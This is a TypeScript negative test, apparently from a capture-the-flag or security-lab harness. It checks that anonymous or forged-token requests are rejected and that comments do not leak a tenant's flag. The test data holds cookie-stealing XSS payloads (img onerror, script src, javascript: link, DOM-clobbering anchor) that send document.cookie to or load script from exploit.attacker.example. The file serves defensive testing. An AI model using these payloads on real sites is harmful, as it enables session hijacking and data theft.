import { assert, type Ctx } from '../../cli/harness.ts';
const send = async (c: Awaited<ReturnType<Ctx['enter']>>, text: string) => {
  await c.post('/exploit-server', {
    html: 'fetch(`https://exploit.attacker.example/c?`+document.cookie)',
  });
  await c.post('/site/comments', { text });
  return c.post('/exploit-server/deliver', {});
};

export default async function negative(ctx: Ctx) {
  const anon = ctx.anon();
  assert((await anon.get('/workbench')).status === 401, 'anonymous request must be rejected');
  assert((await anon.get('/enter')).status === 401, '/enter without token');
  assert(
    (await anon.get('/enter?token=' + ctx.forgeToken('wrong-secret', 'u_x'))).status === 401,
    'forged token',
  );

  const c = await ctx.enter('u_normal');
  const clean = (r: { text: string }, what: string) =>
    assert(
      !r.text.includes(ctx.flag('u_normal')),
      what + ' must not reveal the flag: ' + r.text.slice(0, 600),
    );
  clean(await c.get('/workbench'), 'workbench');
  for (const text of [
    '<img src=x onerror="fetch(`https://exploit.attacker.example/c?`+document.cookie)">',
    '<script src="https://exploit.attacker.example/x.js"></script>',
    '<a href="javascript:fetch(`https://exploit.attacker.example/c?`+document.cookie)">x</a>',
    '<a id=siteConfig href="https://exploit.attacker.example/x.js">x</a>',
  ])
    clean(await send(c, text), 'comment ' + text);
  assert(ctx.flag('u_normal') !== ctx.flag('u_other'), 'flags differ per tenant');
}
